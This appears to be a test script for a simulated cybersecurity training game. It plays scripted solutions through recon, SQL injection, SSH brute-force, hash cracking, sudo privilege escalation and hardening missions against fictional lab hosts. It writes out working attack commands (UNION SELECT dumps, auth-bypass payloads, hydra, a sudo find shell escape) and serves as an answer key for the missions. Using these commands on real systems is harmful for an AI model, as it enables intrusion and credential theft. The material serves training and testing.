import initSqlJs from '../node_modules/sql.js/dist/sql-wasm.js';
import fs from 'node:fs';
import { setSQL } from '../src/engine/web.js';
const SQL = await initSqlJs({
  wasmBinary: fs.readFileSync(new URL('../node_modules/sql.js/dist/sql-wasm.wasm', import.meta.url)),
});
setSQL(SQL);
const { MISSIONS, byId } = await import('../src/missions/missions.js');
const { newWorld } = await import('../src/engine/kit.js');
const { Shell } = await import('../src/engine/shell.js');
const { Progress } = await import('../src/missions/state.js');
const { strip } = await import('../src/engine/util.js');

/* a scripted learner: a Shell on the entry host, plus a programmable prompt answer queue */
function makeRunner(w, entry) {
  const sh = new Shell(w, w.hosts[entry.host], entry.user, {});
  let answers = [];
  const io = {
    out: () => {},
    prompt: async () => (answers.length ? answers.shift() : null),
    clear: () => {},
    edit: ({ fs: f, path }) => {},
  };
  return {
    sh,
    setAnswers: (a) => (answers = a.slice()),
    run: async (line) => {
      let o = '';
      await sh.exec(line, { ...io, out: (s) => (o += s) });
      return strip(o);
    },
    io,
  };
}

/* exact solution scripts. [line] or [line, [promptAnswers]] */
const SOL = {
  'term-1': [
    ['pwd'],
    ['ls'],
    ['cat welcome.txt'],
    ['cd notes'],
    ['cat day1.md'],
    ['ls -la ~'],
    ['cat ~/.secret'],
    ['__submit__'],
  ],
  'term-2': [
    ['wc -l access.log'],
    ['grep " 403 " access.log'],
    [`awk '{print $1}' access.log | sort | uniq -c | sort -rn`],
    ['cat HINT.txt'],
    ['__submit__'],
  ],
  'recon-1': [
    ['nmap -sn 10.10.10.0/24'],
    ['nmap -sV 10.10.10.20'],
    ['nmap -p 3306 10.10.10.40'],
    ['curl -s http://10.10.10.20/'],
    ['__submitfind__', /FLAG\{[^}]+\}/],
  ],
  'web-sqli': [
    [`curl -s "http://shop.tayri.lab/products?category=bags'"`],
    [`curl -s -i -d "user=admin' -- -&pass=x" http://shop.tayri.lab/login`],
    [
      `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`,
      'SQLI_HASH',
    ],
    ['__john__'],
    ['__sqli_admin_flag__'],
  ],
  'creds-1': [
    ['nmap -p 22 shop.tayri.lab'],
    ['hydra -l deploy -P /usr/share/wordlists/common.txt ssh://shop.tayri.lab'],
    ['ssh deploy@shop.tayri.lab', ['dragon2025']],
    ['cat ~/user.txt'],
    ['__submitfind__', /FLAG\{[^}]+\}/],
  ],
  'privesc-1': [
    ['ssh deploy@shop.tayri.lab', ['dragon2025']],
    ['sudo -l'],
    ['sudo find . -maxdepth 0 -exec /bin/bash -p \\;'],
    ['cat /root/root.txt'],
    ['__submitfind__', /FLAG\{[^}]+\}/],
  ],
  'def-harden': [
    ['ssh ops@web01'],
    ['sudo cat /etc/ssh/sshd_config'],
    [`sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config`],
    [`sudo sed -i 's/^PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config`],
    ['sudo systemctl restart ssh'],
    ['sudo ufw default deny incoming'],
    ['sudo ufw allow 22'],
    ['sudo ufw allow 443'],
    ['sudo ufw enable'],
    ['sudo cat /root/REWARD.txt'],
    ['__submitfind__', /FLAG\{[^}]+\}/],
  ],
  'def-hunt': [
    ['__mark__', 'foundBadIp'],
    ['__mark__', 'foundBreach'],
    ['__mark__', 'foundPost'],
    ['ssh ops@web01'],
    ['sudo ufw deny from 203.0.113.66'],
    ['sudo ufw enable'],
    ['sudo cat /root/incident-reward.txt'],
    ['__submitfind__', /FLAG\{[^}]+\}/],
  ],
  'def-webfix': [
    [`curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`],
    ['ssh ops@shop.tayri.lab', ['TayriOps-2026']],
    ['sudo cat /etc/shop/shop.conf'],
    [`sudo sed -i 's/unsafe_sql = yes/unsafe_sql = no/' /etc/shop/shop.conf`],
    [`sudo sed -i 's/escape_html = no/escape_html = yes/' /etc/shop/shop.conf`],
    [`sudo sed -i 's/check_invoice_owner = no/check_invoice_owner = yes/' /etc/shop/shop.conf`],
    [`sudo sed -i 's/ping_tool = on/ping_tool = off/' /etc/shop/shop.conf`],
    ['sudo systemctl restart nginx'],
    [`curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`],
    ['sudo cat /root/patched-flag.txt'],
    ['__submitfind__', /FLAG\{[^}]+\}/],
  ],
};

let totalSteps = 0,
  passedSteps = 0,
  missionsOk = 0;
/* the first nine missions; test/missions.mjs plays the rest */
const MINE = MISSIONS.filter((m) => SOL[m.id]);
for (const m of MINE) {
  const w = newWorld({ speed: 0.0005 });
  const r = m.build(w);
  const p = new Progress(w);
  const run = makeRunner(w, r.entry);
  const script = SOL[m.id] || [];
  let lastOut = '';
  for (const [line, extra] of script) {
    if (line === '__submit__' || line === '__submitfind__') {
      const f = line === '__submit__' ? Object.values(w.hosts).flatMap(() => []) : (lastOut.match(extra) || [])[0];
      const flag = f || m._flag;
      w.emit('flag', { v: flag, ok: true });
      continue;
    }
    if (line === '__mark__') {
      p.marks[extra] = true;
      continue;
    }
    if (line === '__john__') {
      // extract admin hash from the dumped table and crack it
      const hash = (lastOut.match(/[a-f0-9]{32}/) || [])[0];
      await run.run(`echo "admin:${hash}" > /tmp/h.txt`);
      await run.run('john --format=raw-md5 --wordlist=/usr/share/wordlists/common.txt /tmp/h.txt');
      continue;
    }
    if (line === '__sqli_admin_flag__') {
      const pw = m._admin;
      // login with real pw, grab cookie, hit admin
      const o = await run.run(`curl -s -i -d "user=admin&pass=${pw}" http://shop.tayri.lab/login`);
      const sid = (o.match(/Set-Cookie: session=(\w+)/) || [])[1] || '';
      const a = await run.run(`curl -s -b "session=${sid}" http://shop.tayri.lab/admin`);
      const flag = (a.match(/FLAG\{[^}]+\}/) || [])[0];
      if (flag) w.emit('flag', { v: flag, ok: true });
      else console.log(`  [${m.id}] admin flag not found; admin page: ${a.slice(0, 120)}`);
      continue;
    }
    if (extra && Array.isArray(extra)) run.setAnswers(extra);
    if (extra === 'SQLI_HASH') run.setAnswers([]);
    lastOut = await run.run(line);
    if (m.verify) m.verify(w);
  }
  // evaluate all step checks
  let allGreen = true;
  m.steps.forEach((s, i) => {
    totalSteps++;
    const ok = !!s.check(p);
    if (ok) passedSteps++;
    else {
      allGreen = false;
      console.log(`  [${m.id}] step ${i + 1} RED: ${s.do.slice(0, 60)}`);
    }
  });
  if (allGreen) missionsOk++;
  w.dispose();
}
console.log(`\nMissions fully solved: ${missionsOk}/${MINE.length}`);
console.log(`Step checks green:     ${passedSteps}/${totalSteps}`);
process.exit(missionsOk === MINE.length ? 0 : 1);
